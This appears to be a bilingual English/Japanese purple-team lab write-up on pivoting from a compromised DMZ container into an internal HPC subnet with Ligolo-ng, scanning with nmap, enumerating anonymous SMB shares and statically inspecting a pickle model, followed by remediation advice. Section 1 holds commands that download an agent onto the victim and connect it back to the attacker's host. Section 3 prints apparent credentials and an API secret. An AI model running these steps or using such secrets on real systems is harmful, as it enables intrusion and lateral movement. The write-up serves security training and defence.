
---

# Phase 3 & 4: Network Pivoting & AI/HPC Model Audit
# フェーズ3・4：ネットワークピボッティングとAI/HPCモデル監査

## 1. Ligolo-ng Tunneling (DMZ to Internal Subnet)
## 1. Ligolo-ng トンネリング（DMZから内部サブネットへ）

* **Objective / 目的:** Route traffic from Kali (`192.168.1.128`) through the compromised DMZ container (`172.28.0.10`) into the isolated genomic compute subnet (`172.28.0.0/24`) without slow proxychains.
  （プロキシチェーンの遅延なしに、侵害したDMZコンテナ経由でKaliから隔離されたゲノム計算サブネットへ通信をルーティングする。）

* **Commands Executed / 実行コマンド:**
  ```bash
  # Start Proxy on Kali / Kali側でプロキシを起動
  ligolo-proxy -selfcert

  # Deliver & Run Agent via RCE / RCE経由でエージェントを転送・実行
  python3 -c 'import urllib.request; urllib.request.urlretrieve("http://192.168.1", "/tmp/agent")'
  chmod +x /tmp/agent && nohup /tmp/agent -connect 192.168.1.128:11601 -ignore-cert >/dev/null 2>&1 &

  # Inside ligolo-proxy console / プロキシコンソール内操作
  session
  start
  ```

---

## 2. Internal Subnet Discovery (Bypassing gvisor Ping Quirks)
## 2. 内部サブネット探索（gvisorのPing仕様回避）

* **Objective / 目的:** Identify live hosts and open TCP services on `172.28.0.0/24`.
  （内部ネットワーク上の稼働ホストと開放されているTCPサービスを特定する。）
* **Why `-sT -Pn --open`? / フラグ選定理由:** `ligolo-ng` uses a userspace network stack (`gvisor`) that makes standard ping sweeps (`-sn`) report all 256 IPs as up. Full TCP connect scans (`-sT -Pn`) reveal actual listening services.
  （`ligolo-ng`のユーザー空間ネットワークスタック仕様により通常のPingスキャンでは全IPが応答するため、TCP接続スキャンを使用する。）
* **Command / コマンド:**
  ```bash
  nmap -sT -Pn --open -F 172.28.0.0/24
  ```
* **Key Finding / 発見事項:** Discovered internal HPC node at **`172.28.0.50`** exposing SMB (`139`, `445`).
  （SMBポートを公開している内部HPCノード `172.28.0.50` を発見。）

---

## 3. SMB Enumeration & Safe AI Model Auditing
## 3. SMB列挙とAIモデルの安全な静的解析

* **Objective / 目的:** Enumerate anonymous SMB shares and inspect serialized AI model artifacts without triggering arbitrary code execution.
  （匿名SMB共有を列挙し、任意コード実行を引き起こさずにシリアライズされたAIモデルを検査する。）
* **Commands / コマンド:**
  ```bash
  # List & Access Share / 共有の一覧表示とアクセス
  smbclient -N -L //172.28.0.50
  smbclient -N //172.28.0.50/genomic_models -c "get README_INTERNAL.txt; get triton_ips_classifier_v4.pkl"

  # Safe Pickle Inspection (NEVER use pickle.load() on untrusted files)
  # 安全なPickle解析（信頼できないファイルに pickle.load() は絶対に使用しない）
  python3 -m pickletools triton_ips_classifier_v4.pkl
  ```
* **Critical Findings / 重大な発見事項:**
  1. **Hardcoded Credentials / ハードコードされた認証情報:** `kobe_hpc_ops@172.28.0.50` (`KobeBio2026!@#`) in `README_INTERNAL.txt`.
  2. **Exposed API Secret / 露出したAPIシークレット:** `'api_secret': 'KBIC-LIVE-99482-TOKYO'` inside the `.pkl` dictionary.
  3. **Insecure Deserialization Risk / 安全でないデシリアライゼーション:** Legacy Python `.pkl` format allows `__reduce__` payload injection if write access is enabled.

---

## 4. Purple Team Remediation (ISMAP / Zero Trust Alignment)
## 4. パープルチーム防御策（ISMAP・ゼロトラスト準拠）

* **Disable Anonymous SMB / 匿名SMBの無効化:** Enforce SMB3 signing and strict Kerberos/RBAC authentication on genomic storage shares.
* **Migrate `.pkl` to `safetensors` / `safetensors`形式への移行:** Replace legacy Python `pickle` model weights with Hugging Face `safetensors` to eliminate deserialization RCE risks.
* **Secrets Management / シークレット管理:** Rotate `KBIC-LIVE-99482-TOKYO` and move credentials into HashiCorp Vault or AWS Secrets Manager.
